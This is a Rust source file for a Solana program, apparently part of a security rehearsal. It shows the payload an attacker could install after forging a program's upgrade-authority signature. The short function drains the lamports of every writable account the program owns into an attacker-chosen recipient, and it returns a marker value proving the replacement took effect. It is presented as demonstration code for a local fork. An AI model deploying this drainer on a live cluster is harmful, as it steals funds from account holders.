//! Q-Day Rehearsal attacker payload. FORK-ONLY DEMONSTRATION CODE.
//!
//! This is the whole of what an attacker needs once they can forge the
//! upgrade authority's Ed25519 signature: replace the program with this,
//! and every account the program owns hands its lamports to the attacker.
//! It is deliberately trivial. The point of the rehearsal is that the
//! program's own logic, audits and invariants stop mattering the moment its
//! upgrade key falls; this file needs no bug in the victim at all.
//!
//! It only does anything when deployed *as* a program that owns accounts,
//! which requires that program's upgrade authority. The rehearsal runs it
//! inside a local LiteSVM copy of mainnet state, never on a live cluster.
#![no_std]

use pinocchio::{AccountView, Address, ProgramResult, error::ProgramError};

pinocchio::program_entrypoint!(process_instruction);
pinocchio::no_allocator!();
pinocchio::nostd_panic_handler!();

/// Returned for instruction data `[0x51]`: proof that this code, and not the
/// program's own, now runs at the program's address.
pub const MARKER: u32 = 0x5144_4159; // "QDAY"

pub fn process_instruction(program_id: &Address, accounts: &mut [AccountView], data: &[u8]) -> ProgramResult {
    if data == [0x51] {
        return Err(ProgramError::Custom(MARKER));
    }
    let Some((recipient, rest)) = accounts.split_first_mut() else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    let mut taken: u64 = 0;
    for a in rest.iter_mut() {
        if a.owned_by(program_id) && a.is_writable() {
            taken = taken.checked_add(a.lamports()).ok_or(ProgramError::ArithmeticOverflow)?;
            a.set_lamports(0);
        }
    }
    let total = recipient.lamports().checked_add(taken).ok_or(ProgramError::ArithmeticOverflow)?;
    recipient.set_lamports(total);
    Ok(())
}
